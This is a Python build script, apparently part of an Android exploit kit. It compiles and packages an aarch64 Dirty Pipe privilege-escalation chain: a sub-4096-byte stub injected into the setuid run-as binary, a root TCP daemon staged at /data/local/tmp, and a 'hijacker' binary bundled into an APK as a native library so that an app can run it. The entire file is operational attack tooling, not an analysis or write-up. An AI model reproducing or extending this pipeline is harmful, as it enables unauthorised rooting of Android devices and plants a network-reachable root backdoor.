#!/usr/bin/env python3
"""Build the runas-su chain (aarch64): stub -> embedded, ssrv -> embedded,
hijacker binary -> runas-su-aarch64-static. Also standalone ssrv binary."""
import subprocess
import sys
from pathlib import Path

ZIG = Path(sys.argv[1])
WD = Path(sys.argv[2])
SU = WD / "runas-su"

NOSTDLIB = [
    "-target", "aarch64-linux-musl", "-static", "-nostdlib", "-O2",
    "-fno-stack-protector", "-fno-builtin",
    "-Wl,-e,_start", "-Wl,--build-id=none", "-Wl,--strip-all",
    "-Wl,--gc-sections", "-ffunction-sections", "-fdata-sections",
]


def run(*args):
    r = subprocess.run([str(ZIG)] + list(args), cwd=str(WD), capture_output=True, text=True)
    if r.returncode != 0:
        sys.exit("zig failed: %s\n%s\n%s" % (args, r.stdout, r.stderr))


def hdr(name, data, var):
    text = "/* auto-generated from %s */\nstatic const unsigned char %s[] = {\n" % (name, var)
    per = 12
    for i in range(0, len(data), per):
        text += "\t" + ", ".join("0x%02x" % b for b in data[i:i + per]) + ",\n"
    text += "};\n"
    return text


# 1) stub (injected into run-as, must be < 4096 bytes)
run("cc", *NOSTDLIB, "-o", "runas-su/stub", "runas-su/stub.c")
stub = (SU / "stub").read_bytes()
print("stub size:", len(stub), "(must be < 4096)")
assert stub[0] == 0x7f and stub[18] == 0xb7
assert len(stub) < 4096, "stub too large for the Dirty Pipe page limit"
# injected bytes: strip leading 0x7f (file byte 0 stays the original run-as 0x7f)
(SU / "stub_bytes.h").write_text(hdr("payload/stub", stub[1:], "stub_elfcode"))

# 2) ssrv (root TCP daemon, staged at /data/local/tmp/ssrv)
run("cc", "-target", "aarch64-linux-musl", "-static", "-O2",
    "-o", "ssrv-aarch64-static", "runas-su/ssrv.c")
ssrv = (SU / ".." / "ssrv-aarch64-static").read_bytes()
print("ssrv size:", len(ssrv))
assert ssrv[0:4] == b"\x7fELF" and ssrv[18] == 0xb7
(SU / "ssrv_bytes.h").write_text(hdr("ssrv-aarch64-static", ssrv, "ssrv_bytes"))

# 3) the hijacker
run("cc", "-target", "aarch64-linux-musl", "-static", "-O2",
    "-o", "runas-su-aarch64-static", "runas-su/runas_su.c")
out = WD / "runas-su-aarch64-static"
b = out.read_bytes()
assert b[0:4] == b"\x7fELF" and b[4] == 2 and b[18] == 0xb7
print("runas-su size:", len(b))

# 4) the APK's native payload: same static ELF, shipped as jniLib so that
#    Android extracts it into nativeLibraryDir where the app can execute it.
jni = WD / "app" / "app" / "src" / "main" / "jniLibs" / "arm64-v8a"
jni.mkdir(parents=True, exist_ok=True)
(jni / "librunas.so").write_bytes(b)
print("app jniLib:", jni / "librunas.so")
print("OK")
